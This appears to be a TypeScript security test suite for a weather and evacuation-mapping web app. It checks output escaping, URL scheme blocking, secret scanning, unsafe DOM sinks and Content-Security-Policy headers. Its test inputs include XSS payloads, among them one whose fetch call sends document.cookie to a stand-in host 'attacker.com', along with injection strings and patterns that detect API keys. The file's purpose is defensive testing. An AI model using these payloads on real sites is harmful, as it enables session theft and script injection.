import { escapeHtml, escapeXml, sanitizeExternalUrl, sanitizeTextInput } from '../src/utils/htmlEscape';
import { analyzeRegionalEvacuationAndRouting, exportEvacuationPlanToKml } from '../src/utils/evacuationRouting';
import { GLOBAL_STATIONS, CURRENT_OBSERVATIONS } from '../src/data/mockWeather';
import fs from 'fs';
import path from 'path';

export function runSecurityTests(): { total: number; passed: number; failed: number } {
  let total = 0;
  let passed = 0;
  let failed = 0;

  function assert(condition: boolean, testName: string) {
    total++;
    if (condition) {
      passed++;
      console.log(`  ✓ [SECURITY] ${testName}`);
    } else {
      failed++;
      console.error(`  ✗ [SECURITY] FAIL: ${testName}`);
    }
  }

  console.log('\n--- Running Security & Vulnerability Defense Tests ---');

  // 1. Cross-Site Scripting (XSS) & XML/KML Sanitization Tests
  const scriptPayload = '<script>alert("xss")</script>';
  const escapedScript = escapeHtml(scriptPayload);
  assert(!escapedScript.includes('<script>') && escapedScript.includes('&lt;script&gt;'), 'Script tags are strictly entity-encoded');

  const imgPayload = '<img src=x onerror="fetch(\'https://attacker.com?c=\'+document.cookie)">';
  const escapedImg = escapeHtml(imgPayload);
  assert(!escapedImg.includes('<img') && escapedImg.includes('&lt;img') && escapedImg.includes('&quot;'), 'Image tag angle brackets and quotes are entity-encoded preventing element execution');

  const attrBreakout = 'foo" onfocus="alert(1)" class="evil';
  const escapedAttr = escapeHtml(attrBreakout);
  assert(!escapedAttr.includes('"'), 'Double quotes are encoded to &quot; preventing attribute breakout');

  const singleQuoteBreakout = "user' or '1'='1";
  const escapedSingleQuote = escapeHtml(singleQuoteBreakout);
  assert(!escapedSingleQuote.includes("'"), 'Single quotes are encoded to &#39;');

  assert(escapeHtml(null) === '', 'Null input safely yields empty string');
  assert(escapeHtml(undefined) === '', 'Undefined input safely yields empty string');

  const xmlEscaped = escapeXml(`Storm & Flood <script>alert('x')</script> "Zone"`);
  assert(
    !xmlEscaped.includes('<script>') &&
      xmlEscaped.includes('&amp;') &&
      xmlEscaped.includes('&lt;script&gt;') &&
      xmlEscaped.includes('&apos;x&apos;') &&
      xmlEscaped.includes('&quot;Zone&quot;'),
    'escapeXml entity-encodes XML special characters (&, <, >, ", \')'
  );

  const sanitizedControl = sanitizeTextInput('  Addis\x00Ababa\x1FStation  ', 16);
  assert(sanitizedControl === 'AddisAbabaStatio', 'sanitizeTextInput strips ASCII control chars and enforces length bounds');

  // KML export XML injection defense
  const sampleStation = GLOBAL_STATIONS[0];
  const sampleObs = CURRENT_OBSERVATIONS[sampleStation.id];
  const evacReport = analyzeRegionalEvacuationAndRouting({
    station: sampleStation,
    obs: sampleObs,
    alerts: [],
    scenario: 'FLASH_FLOOD',
  });
  const maliciousStationName = 'Bole</name><script>alert(1)</script><name>';
  const kmlOutput = exportEvacuationPlanToKml(evacReport, maliciousStationName);
  assert(
    !kmlOutput.includes('<script>alert(1)</script>') && kmlOutput.includes('&lt;script&gt;alert(1)&lt;/script&gt;'),
    'exportEvacuationPlanToKml safely encodes XML tags inside station names and metadata'
  );

  // 2. Malicious URL Scheme Neutralization
  assert(sanitizeExternalUrl('javascript:alert(document.cookie)') === '#', 'javascript: URI scheme is blocked and sanitized to #');
  assert(sanitizeExternalUrl('data:text/html,<script>alert(1)</script>') === '#', 'data: URI scheme is blocked');
  assert(sanitizeExternalUrl('vbscript:msgbox("pwnd")') === '#', 'vbscript: URI scheme is blocked');
  assert(sanitizeExternalUrl('https://open-meteo.com/v1/forecast') === 'https://open-meteo.com/v1/forecast', 'Valid HTTPS URL is preserved');
  assert(sanitizeExternalUrl('http://weather.org/data') === 'http://weather.org/data', 'Valid HTTP URL is preserved');

  // 3. Automated Secret Scanning Across Source Files
  const srcDir = path.resolve(process.cwd(), 'src');
  const files: string[] = [];

  function collectFiles(dir: string) {
    const entries = fs.readdirSync(dir, { withFileTypes: true });
    for (const ent of entries) {
      const full = path.join(dir, ent.name);
      if (ent.isDirectory()) {
        collectFiles(full);
      } else if (/\.(ts|tsx|js|jsx)$/.test(ent.name)) {
        files.push(full);
      }
    }
  }

  collectFiles(srcDir);
  assert(files.length > 20, `Scanned ${files.length} source code files for accidental secret leakage`);

  let hardcodedSecretsFound = 0;
  const secretPatterns = [
    /AIzaSy[0-9A-Za-z-_]{33}/,
    /sk-[0-9A-Za-z]{32,}/,
    /AKIA[0-9A-Z]{16}/,
    /-----BEGIN (RSA|EC|OPENSSH) PRIVATE KEY-----/,
  ];

  for (const file of files) {
    const content = fs.readFileSync(file, 'utf-8');
    for (const pat of secretPatterns) {
      if (pat.test(content)) {
        console.error(`  ✗ [SECURITY] Detected potential secret pattern in ${file}`);
        hardcodedSecretsFound++;
      }
    }
  }

  assert(hardcodedSecretsFound === 0, 'Zero hardcoded API secrets or private cryptographic keys detected in src/');

  // 4. Static DOM Safety & Insecure Transport Checks
  let unsafeDomPrimitives = 0;
  let insecureHttpRefs = 0;
  for (const file of files) {
    const content = fs.readFileSync(file, 'utf-8');
    if (/dangerouslySetInnerHTML|\.innerHTML\s*=/.test(content)) {
      console.error(`  ✗ [SECURITY] Detected unsafe DOM injection primitive in ${file}`);
      unsafeDomPrimitives++;
    }
    const sanitizedForXmlNs = content
      .replace(/http:\/\/www\.opengis\.net\/kml\/2\.2/g, '')
      .replace(/http:\/\/www\.w3\.org\/2000\/svg/g, '');
    if (/['"`]http:\/\/(?!localhost|127\.0\.0\.1)/.test(sanitizedForXmlNs)) {
      console.error(`  ✗ [SECURITY] Detected unencrypted http:// external URL in ${file}`);
      insecureHttpRefs++;
    }
  }
  assert(unsafeDomPrimitives === 0, 'Zero raw innerHTML or dangerouslySetInnerHTML sinks present in src/');
  assert(insecureHttpRefs === 0, 'All external API and tile endpoints enforce HTTPS transport');

  // 5. Leaflet Map Popup Escaping, Storage Schema Guards & Sanitization Coverage
  const gisMapSrc = fs.readFileSync(path.resolve(srcDir, 'components/GisMapStudio.tsx'), 'utf-8');
  assert(
    gisMapSrc.includes('escapeHtml(strike.id)') &&
      gisMapSrc.includes('escapeHtml(currentAodPreset.label)') &&
      gisMapSrc.includes('escapeHtml(rec.name)'),
    'Dynamic Leaflet popups entity-encode lightning, AOD preset, and receptor fields'
  );

  const metApiSrc = fs.readFileSync(path.resolve(srcDir, 'services/metApi.ts'), 'utf-8');
  assert(
    metApiSrc.includes('isValidEarlyWarningAlert') && metApiSrc.includes('sanitizeTextInput'),
    'Persisted alert storage parser and dispatch/SQL handlers enforce schema validation and input sanitization'
  );

  const searchModalSrc = fs.readFileSync(path.resolve(srcDir, 'components/GlobalSearchModal.tsx'), 'utf-8');
  assert(
    searchModalSrc.includes('isValidGeoLocationResult') && searchModalSrc.includes('sanitizeTextInput'),
    'GlobalSearchModal validates stored locations and sanitizes search queries'
  );

  const earlyWarningsSrc = fs.readFileSync(path.resolve(srcDir, 'components/EarlyWarnings.tsx'), 'utf-8');
  assert(
    earlyWarningsSrc.includes('sanitizeTextInput') && earlyWarningsSrc.includes('escapeXml(selectedAlert.headline)'),
    'EarlyWarnings sanitizes bulletin inputs and escapes CAP-XML preview payloads'
  );

  // 6. Content-Security-Policy (CSP) Verification across Hosting Headers & Entry HTML
  const headersContent = fs.readFileSync(path.resolve(process.cwd(), 'public/_headers'), 'utf-8');
  const vercelContent = fs.readFileSync(path.resolve(process.cwd(), 'vercel.json'), 'utf-8');
  const indexHtmlContent = fs.readFileSync(path.resolve(process.cwd(), 'index.html'), 'utf-8');

  assert(
    headersContent.includes('Content-Security-Policy:') &&
      headersContent.includes("object-src 'none'") &&
      headersContent.includes("worker-src 'self' blob:") &&
      headersContent.includes('frame-ancestors'),
    'public/_headers enforces Content-Security-Policy with strict object-src, worker-src, and frame-ancestors'
  );
  assert(
    vercelContent.includes('"Content-Security-Policy"') &&
      vercelContent.includes("object-src 'none'") &&
      vercelContent.includes("worker-src 'self' blob:"),
    'vercel.json enforces matching Content-Security-Policy headers'
  );
  assert(
    indexHtmlContent.includes('http-equiv="Content-Security-Policy"') &&
      indexHtmlContent.includes("object-src 'none'") &&
      indexHtmlContent.includes("base-uri 'self'"),
    'index.html includes Content-Security-Policy fallback meta policy'
  );

  return { total, passed, failed };
}

